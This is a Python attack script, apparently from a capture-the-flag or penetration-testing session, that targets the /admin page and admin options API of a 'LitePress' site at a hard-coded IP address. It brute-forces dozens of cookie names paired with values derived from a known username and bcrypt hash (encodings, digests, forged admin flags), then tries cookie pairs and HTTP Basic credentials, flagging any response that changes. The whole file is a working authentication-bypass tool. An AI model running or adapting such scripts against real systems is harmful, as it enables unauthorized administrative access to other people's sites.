# -*- coding: utf-8 -*-
"""Cookie / auth-token oracle on /admin (HTML page) — find any cookie name+value that flips the page."""
import requests, hashlib, base64, itertools, sys

B = "http://110.42.47.164:32092"
ADMIN = B + "/admin"
BASE_MARK = "请先"          # shown when not logged in
OPT = B + "/lp-json/lp/v2/admin/options"

USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"
BODY = HASH[7:]           # 7fPgbkMZ...
SALT = HASH[7:29]         # 7fPgbkMZgT04ncGAPfYxUu
H2 = hashlib.md5(HASH.encode()).hexdigest()
H3 = hashlib.sha1(HASH.encode()).hexdigest()
H4 = hashlib.sha256(HASH.encode()).hexdigest()
U2 = hashlib.md5(USER.encode()).hexdigest()
U3 = hashlib.sha1(USER.encode()).hexdigest()
U4 = hashlib.sha256(USER.encode()).hexdigest()

VALUES = {
    "user": USER, "hash": HASH, "body": BODY, "salt": SALT,
    "md5hash": H2, "sha1hash": H3, "sha256hash": H4,
    "md5user": U2, "sha1user": U3, "sha256user": U4,
    "b64user": base64.b64encode(USER.encode()).decode(),
    "b64hash": base64.b64encode(HASH.encode()).decode(),
    "1": "1", "true": "true", "admin": "admin", "yes": "yes", "on": "on",
    "userhash": USER + "|" + HASH, "userhash2": USER + ":" + HASH,
    "jwtish": base64.b64encode(('{"user":"%s","admin":true}' % USER).encode()).decode().rstrip("="),
}

NAMES = ["lp_admin", "lp_auth", "lp_session", "lp_token", "lp_user", "lp_role", "lp_logged_in",
         "lp_login", "lp_uid", "lp_pass", "lp_key", "lp_sig", "lp_signed", "lp_remember",
         "litepress_admin", "litepress_auth", "litepress_session", "litepress_token",
         "litepress_user", "admin", "auth", "session", "token", "user", "uid", "username",
         "user_login", "logged_in", "login", "is_admin", "role", "pass", "user_pass",
         "credential", "creds", "PHPSESSID", "admin_session", "admin_token", "admin_auth"]

def get(url, cookies=None, headers=None):
    for _ in range(3):
        try:
            return requests.get(url, cookies=cookies, headers=headers, timeout=15,
                                allow_redirects=False)
        except Exception:
            pass
    return None


base = get(ADMIN)
print("baseline /admin: %s len=%d logged_out=%s" % (base.status_code, len(base.content),
                                                    BASE_MARK in base.text))
baseopt = get(OPT)
print("baseline /admin/options: %s len=%d body=%s" % (baseopt.status_code, len(baseopt.content),
                                                      baseopt.text[:120]))

hits = []
n = 0
for name in NAMES:
    for vk, val in VALUES.items():
        r = get(ADMIN, cookies={name: val})
        n += 1
        if r is None:
            continue
        if BASE_MARK not in r.text or len(r.content) != len(base.content):
            hits.append((name, vk, val[:40], r.status_code, len(r.content)))
            print("  HIT /admin  %-18s %-10s %-42r %s len=%d" % (name, vk, val[:40], r.status_code, len(r.content)))
print("tried %d cookie combos on /admin, hits=%d" % (n, len(hits)))

# two-cookie combos (user + pass style)
pairs = []
for a in ["lp_user", "lp_username", "user_login", "user", "lp_admin_user"]:
    for b in ["lp_pass", "lp_password", "user_pass", "pass", "lp_admin_pass"]:
        pairs.append((a, b))
n2 = 0
for a, b in pairs:
    r = get(ADMIN, cookies={a: USER, b: HASH})
    n2 += 1
    if r and (BASE_MARK not in r.text or len(r.content) != len(base.content)):
        print("  HIT pair %s/%s len=%d" % (a, b, len(r.content)))
    r = get(OPT, cookies={a: USER, b: HASH})
    if r and r.status_code != 403:
        print("  HIT-OPT pair %s/%s %s %r" % (a, b, r.status_code, r.text[:200]))
print("tried %d cookie pairs" % n2)

# HTTP Basic with more password shapes
print("\n-- basic auth --")
for pw in ["", HASH, BODY, SALT, H2, H3, H4, USER, "admin", "adm_7f59bf"]:
    r = requests.get(OPT, auth=(USER, pw), timeout=15)
    print("  basic %-20r -> %s %r" % (pw[:20], r.status_code, r.text[:80]))
